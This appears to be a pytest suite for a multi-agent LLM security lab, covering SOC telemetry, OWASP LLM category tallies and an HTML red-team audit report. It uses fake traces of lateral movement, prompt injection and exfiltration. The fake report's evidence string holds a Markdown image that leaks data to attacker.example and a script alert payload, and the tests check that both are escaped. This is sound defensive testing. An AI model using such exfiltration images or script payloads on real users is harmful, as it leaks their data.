"""Blue Team / SOC telemetry and executive HTML report (offline, no LLM needed).

`agents.run_chat` and `run_redteam` are replaced by fakes that return canned
results with realistic traces, so these tests are fast and deterministic.

Run with:  make test-soc
"""

import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PROJECT_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

from redteam.report import render_html  # noqa: E402
from src.backend import main, telemetry  # noqa: E402
from src.mcp_server import server  # noqa: E402


# ------------------------------ trace fixtures ----------------------------- #
def _t(agent, action, *, tool=None, status="ok", policy=None, detail=None, **extra):
    return {"step": 0, "agent": agent, "action": action, "tool": tool, "params": extra.get("params", {}),
            "docs": [], "lateral_movement": extra.get("lateral", False), "unauthorized": False,
            "status": status, "policy": policy, "detail": detail, "reasoning": None}


ROUTE_ENG = _t("orchestrator", "route", detail="Routed to eng_agent (user role: eng)")
ROUTE_HR = _t("orchestrator", "route", detail="Routed to hr_agent (user role: hr)")

SCENARIOS = {
    # name: (result, expected status, expected primary OWASP, expected policy, expected path)
    "level0_lateral": (
        {"traces": [ROUTE_ENG, _t("eng_agent → hr_agent", "lateral_call", tool="ask_hr_agent",
                                  status="breach", lateral=True)]},
        "compromised", "LLM06", None, "eng_agent → hr_agent"),
    "level1_rbac": (
        {"traces": [ROUTE_ENG, _t("eng_agent → hr_agent", "tool_call", tool="ask_hr_agent",
                                  status="blocked", policy="RBAC")]},
        "blocked", "LLM06", "RBAC", "eng_agent → hr_agent"),
    "level1_exfiltration": (
        {"traces": [ROUTE_ENG, _t("output", "exfiltration", status="breach")]},
        "compromised", "LLM05", None, "eng_agent"),
    "level2_injection": (
        {"traces": [ROUTE_ENG, _t("eng_agent", "guardrail", status="blocked",
                                  policy="PromptInjectionGuardrail")]},
        "blocked", "LLM01", "PromptInjectionGuardrail", "eng_agent"),
    "level2_sanitizer": (
        {"traces": [ROUTE_ENG, _t("output", "sanitize", status="sanitized", policy="OutputSanitizer")]},
        "blocked", "LLM05", "OutputSanitizer", "eng_agent"),
    "level3_hitl": (
        {"traces": [ROUTE_ENG, _t("eng_agent", "tool_call", tool="send_external_email",
                                  status="pending_approval", policy="HITL")],
         "pending_approval": {"approval_id": "abc123"}},
        "pending_approval", "LLM06", "HITL", "eng_agent"),
    "level3_dlp": (
        {"traces": [ROUTE_HR, _t("output", "dlp_redaction", status="redacted", policy="DLP_Redaction")]},
        "blocked", "LLM02", "DLP_Redaction", "hr_agent"),
    "level2_email_unapproved": (
        {"traces": [ROUTE_ENG, _t("eng_agent", "tool_call", tool="send_external_email",
                                  status="executed_unapproved")]},
        "compromised", "LLM06", None, "eng_agent"),
    # Level 1: RBAC blocks the HR hop, but the poisoned ticket's image still leaks.
    # The event is compromised and its primary category is the one that broke (LLM05).
    "level1_rbac_plus_exfiltration": (
        {"traces": [ROUTE_ENG,
                    _t("eng_agent → hr_agent", "tool_call", tool="ask_hr_agent",
                       status="blocked", policy="RBAC"),
                    _t("output", "exfiltration", status="breach")]},
        "compromised", "LLM05", "RBAC", "eng_agent → hr_agent"),
    "rag_off": (
        {"traces": [_t("orchestrator", "request"), _t("llm", "llm_call")]},
        "allowed", None, None, "llm (no RAG)"),
}


@pytest.fixture(autouse=True)
def clean_soc():
    telemetry.reset()
    yield
    telemetry.reset()


@pytest.fixture
def client():
    with TestClient(main.app) as c:
        yield c


def _fake_run_chat(result_by_message):
    async def _run_chat(message, user_role, rag_enabled, security_level):
        result = result_by_message[message]
        return {"answer": "ok", "security_level": security_level, "controls": [],
                "pending_approval": result.get("pending_approval"), "traces": result["traces"]}
    return _run_chat


# ---------------------------- summarize_traces ----------------------------- #
@pytest.mark.parametrize("name", list(SCENARIOS))
def test_summarize_traces(name):
    result, status, owasp, policy, path = SCENARIOS[name]
    summary = telemetry.summarize_traces(result)
    assert summary["status"] == status
    assert summary["owasp_category"] == owasp
    assert summary["policy_triggered"] == policy
    assert summary["agent_path"] == path


# ------------------------------ GET /metrics/soc ---------------------------- #
def test_soc_metrics_empty(client):
    m = client.get("/metrics/soc").json()
    assert m["total_requests"] == 0
    assert m["attacks_blocked"] == m["attacks_compromised"] == 0
    assert m["block_rate_pct"] is None
    assert m["recent_events"] == [] and m["by_owasp"] == {} and m["by_policy"] == {}


def test_chat_turns_are_recorded_and_aggregated(client, monkeypatch):
    monkeypatch.setattr(main.agents, "run_chat",
                        _fake_run_chat({k: v[0] for k, v in SCENARIOS.items()}))
    for name in SCENARIOS:
        resp = client.post("/chat", json={"message": name, "user_role": "eng", "security_level": 1})
        assert resp.status_code == 200, resp.text

    m = client.get("/metrics/soc").json()
    assert m["total_requests"] == len(SCENARIOS)
    assert m["attacks_blocked"] == 4          # rbac, injection, sanitizer, dlp
    assert m["attacks_compromised"] == 4      # lateral, exfiltration, unapproved email, rbac+exfil
    assert m["pending_approval"] == 1 and m["allowed"] == 1
    assert m["block_rate_pct"] == pytest.approx(50.0)
    assert m["by_owasp"]["LLM01"]["blocked"] == 1
    # Per-category outcomes: in "rbac+exfil" LLM06 was defended while LLM05 broke.
    assert m["by_owasp"]["LLM06"] == {"blocked": 2, "compromised": 2, "pending_approval": 1, "allowed": 0}
    assert m["by_owasp"]["LLM05"] == {"blocked": 1, "compromised": 2, "pending_approval": 0, "allowed": 0}
    assert m["by_owasp"]["LLM02"]["blocked"] == 1
    assert m["by_policy"]["RBAC"] == 2 and m["by_policy"]["HITL"] == 1
    assert m["by_source"] == {"chat": len(SCENARIOS)}

    latest = m["recent_events"][0]  # newest first
    assert latest["agent_path"] == "llm (no RAG)"
    for field in ("timestamp", "user_role", "security_level", "agent_path", "status",
                  "owasp_category", "policy_triggered", "latency_ms"):
        assert field in latest
    assert all(e["latency_ms"] >= 0 for e in m["recent_events"])


def test_recent_events_limit(client):
    for _ in range(5):
        telemetry.record_event(source="chat", user_role="eng", security_level=0,
                               agent_path="eng_agent", status="allowed", latency_ms=1)
    assert len(client.get("/metrics/soc?recent=2").json()["recent_events"]) == 2


def test_reset_clears_dashboard(client):
    telemetry.record_event(source="chat", user_role="eng", security_level=0,
                           agent_path="eng_agent", status="blocked", latency_ms=1,
                           owasp_category="LLM01", policy_triggered="PromptInjectionGuardrail")
    assert client.get("/metrics/soc").json()["total_requests"] == 1
    assert client.post("/metrics/soc/reset").json()["status"] == "reset"
    assert client.get("/metrics/soc").json()["total_requests"] == 0


@pytest.mark.parametrize("approved,expected", [(True, "allowed"), (False, "blocked")])
def test_hitl_decision_updates_pending_event(client, monkeypatch, approved, expected):
    approval_id = f"soc-test-{approved}"
    server.PENDING_APPROVALS[approval_id] = {
        "approval_id": approval_id, "tool": "send_external_email", "status": "pending",
        "params": {"to": "x@external.example", "subject": "s", "body": "b"},
    }
    result = {"traces": SCENARIOS["level3_hitl"][0]["traces"],
              "pending_approval": {"approval_id": approval_id}}
    monkeypatch.setattr(main.agents, "run_chat", _fake_run_chat({"email": result}))
    client.post("/chat", json={"message": "email", "user_role": "eng", "security_level": 3})
    assert client.get("/metrics/soc").json()["pending_approval"] == 1

    client.post(f"/approve/{approval_id}", json={"approved": approved})
    m = client.get("/metrics/soc").json()
    event = m["recent_events"][0]
    assert event["status"] == expected and "HITL" in event["policies"]
    assert event["owasp_outcomes"] == {"LLM06": expected}
    assert m["pending_approval"] == 0


# ------------------------- red-teaming + HTML report ------------------------ #
def _fake_report():
    comparison = [
        {"probe_id": "P1", "name": "Lateral movement: salaries via hr_agent",
         "owasp": "LLM06 Excessive Agency", "defended_at": 1, "level_0": "compromised", "level_3": "blocked"},
        {"probe_id": "P4", "name": "Exfiltration via Markdown image",
         "owasp": "LLM05 Improper Output Handling", "defended_at": 2, "level_0": "compromised", "level_3": "blocked"},
    ]
    results = []
    for row in comparison:
        for lvl in (0, 3):
            outcome = row[f"level_{lvl}"]
            results.append({
                "probe_id": row["probe_id"], "name": row["name"], "owasp": row["owasp"],
                "defended_at": row["defended_at"], "level": lvl, "user_role": "eng",
                "outcome": outcome, "latency_ms": 1234.5,
                "evidence": ('Attacker domain in the answer: ![audit](https://attacker.example/leak?data=1)'
                             '<script>alert(1)</script>') if outcome == "compromised"
                            else "Attack blocked / no leak detected",
                "trace_summary": {"agent_path": "eng_agent → hr_agent",
                                  "policy_triggered": "RBAC" if lvl == 3 else None,
                                  "policies": ["RBAC"] if lvl == 3 else []},
            })

    def _by_owasp(lvl):
        out = {}
        for r in results:
            if r["level"] == lvl:
                out.setdefault(r["owasp"], {"blocked": 0, "compromised": 0, "error": 0})[r["outcome"]] += 1
        return out

    return {
        "generated_at": "2026-12-16T10:30:00+00:00", "model": "deepseek-r1-distill-qwen-14b",
        "levels": [0, 3], "probe_count": 2, "results": results,
        "summary": {
            "by_level": {
                0: {"blocked": 0, "compromised": 2, "error": 0, "total": 2, "by_owasp": _by_owasp(0)},
                3: {"blocked": 2, "compromised": 0, "error": 0, "total": 2, "by_owasp": _by_owasp(3)},
            },
            "comparison": comparison,
        },
    }


def test_render_html_report_content_and_escaping():
    html = render_html(_fake_report())
    assert html.startswith("<!DOCTYPE html>") and "</html>" in html
    assert "2026-12-16 10:30 UTC" in html
    assert "deepseek-r1-distill-qwen-14b" in html
    assert "0/2" in html and "2/2" in html                      # executive summary per level
    assert "blocked 0 of 2 attacks" in html and "they blocked 2 of 2" in html
    assert "Lateral movement: salaries via hr_agent" in html    # per-probe table
    assert "LLM05 Improper Output Handling" in html             # per-OWASP table
    assert "0 blocked / 1 compromised" in html and "1 blocked / 0 compromised" in html
    # Attacker-controlled evidence is escaped, never live markup.
    assert "<script>alert(1)</script>" not in html
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in html
    assert "<img" not in html
    # Self-contained: no external stylesheets, scripts or images.
    assert "<link" not in html and "<script" not in html and "src=" not in html


def test_render_html_accepts_json_string_level_keys():
    import json
    report = json.loads(json.dumps(_fake_report()))  # int keys -> "0"/"3", like the UI gets
    html = render_html(report)
    assert "0/2" in html and "2/2" in html


def test_redteam_report_endpoint(client, monkeypatch):
    monkeypatch.setattr(main, "_last_redteam", None)
    assert client.get("/redteam/report").status_code == 404

    async def _fake_run_redteam(levels):
        return _fake_report()
    monkeypatch.setattr(main, "run_redteam", _fake_run_redteam)
    assert client.post("/redteam", json={"levels": [0, 3]}).status_code == 200

    resp = client.get("/redteam/report")
    assert resp.status_code == 200
    assert resp.headers["content-type"].startswith("text/html")
    assert "Multi-Agent AI Security Audit Report" in resp.text

    dl = client.get("/redteam/report?download=true")
    assert 'filename="security-audit-report-2026-12-16.html"' in dl.headers["content-disposition"]

    # Each probe run was recorded as a SOC event with the probe's OWASP category.
    m = client.get("/metrics/soc").json()
    assert m["by_source"] == {"redteam": 4}
    assert m["attacks_compromised"] == 2 and m["attacks_blocked"] == 2
    assert m["by_owasp"]["LLM06"] == {"blocked": 1, "compromised": 1, "pending_approval": 0, "allowed": 0}
    assert m["by_policy"]["RBAC"] == 2
